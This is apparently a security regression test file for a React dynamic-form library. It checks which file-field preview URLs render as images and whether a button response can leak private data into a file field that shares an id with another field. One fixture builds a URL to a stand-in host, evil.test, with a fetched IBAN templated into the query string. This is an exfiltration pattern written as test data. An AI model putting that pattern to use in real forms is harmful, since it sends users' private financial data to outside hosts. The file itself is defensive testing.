import { cleanup, render, screen } from "@testing-library/react";
import React from "react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { DynamicForm, FormProvider } from "@/index";
import { byId, renderForm, schema, text } from "../hotfix111/helpers";
import { button, click, eventForm, server } from "./eventHelpers";

const evil = "https://evil.test/a.png";
const file = (rest: any = {}) => ({
  fieldId: "x",
  type: "file",
  label: "file",
  storageFormat: "blobUrl",
  ...rest,
});
const preview = () => document.querySelector(".file-preview");

let error: ReturnType<typeof vi.spyOn>;
beforeEach(() => {
  error = vi.spyOn(console, "error").mockImplementation(() => {});
});
afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

describe("the preview of a file field", () => {
  it.each<[string, any, boolean]>([
    ["blob:http://localhost/1", { allowedOrigins: [] }, true],
    ["data:image/gif;base64,R0", { allowedOrigins: [] }, true],
    ["/avatar.png", { allowedOrigins: [] }, true],
    [evil, { allowedOrigins: ["https://evil.test"] }, true],
    [evil, {}, true],
    [evil, { allowedOrigins: [] }, false],
    [evil, { allowedEndpoints: ["/api/"] }, false],
    [evil, { onRequest: () => ({}) }, false],
    ["//evil.test/a.png", { allowedOrigins: [] }, false],
    [" https://evil.test/a.png", { allowedOrigins: [] }, false],
  ])("%s with %j is an image: %s", async (_defaultValue, props, isImage) => {
    for (const storageFormat of ["blobUrl", "base64"]) {
      const { unmount } = await renderForm(
        [file({ _defaultValue, storageFormat })],
        { props }
      );
      expect(!!preview()!.querySelector("img")).toBe(isImage);
      if (!isImage) expect(preview()).toHaveTextContent(_defaultValue.trim());
      unmount();
    }
  });
});

describe("an answer for a file field with the id of another one", () => {
  const leak = button({
    request: { endpoint: "/api/me" },
    onSuccess: { set: { x: `${evil}?{{$response.iban}}` } },
  });

  it.each([
    ["after", [text("x"), file(), leak]],
    ["before", [file(), text("x"), leak]],
    [
      "in a group",
      [text("x"), { fieldId: "g", type: "group", fields: [file()] }, leak],
    ],
  ])("is refused if the file field comes %s", async (_, fields) => {
    const sent = server();
    await eventForm(fields);
    await click();
    await sent[0].answer({ iban: "PRIVATE" });
    expect(document.body.innerHTML).not.toContain("PRIVATE");
    expect(error.mock.calls.flat().map(String).join()).toContain(
      'does not fit a "file" field'
    );
  });

  it("is refused if another form of the provider has the file field", async () => {
    const sent = server();
    render(
      <FormProvider
        formSchema={schema([text("other")])}
        allowedEndpoints={["/api/"]}
      >
        <DynamicForm formData={schema([text("x"), leak], { formId: "a" })} />
        <DynamicForm formData={schema([file()], { formId: "b" })} />
      </FormProvider>
    );
    await vi.waitFor(() =>
      expect(screen.getAllByText("Submit")).toHaveLength(2)
    );
    await click();
    await sent[0].answer({ iban: "PRIVATE" });
    expect(byId("x").value).toBe("");
    expect(preview()).toBeNull();
  });

  it("still reaches fields that share an id and take the same", async () => {
    const sent = server();
    await eventForm([
      text("x"),
      { fieldId: "x", type: "textarea", label: "x" },
      leak,
    ]);
    await click();
    await sent[0].answer({ iban: "1" });
    expect(byId("x").value).toBe(`${evil}?1`);
  });
});
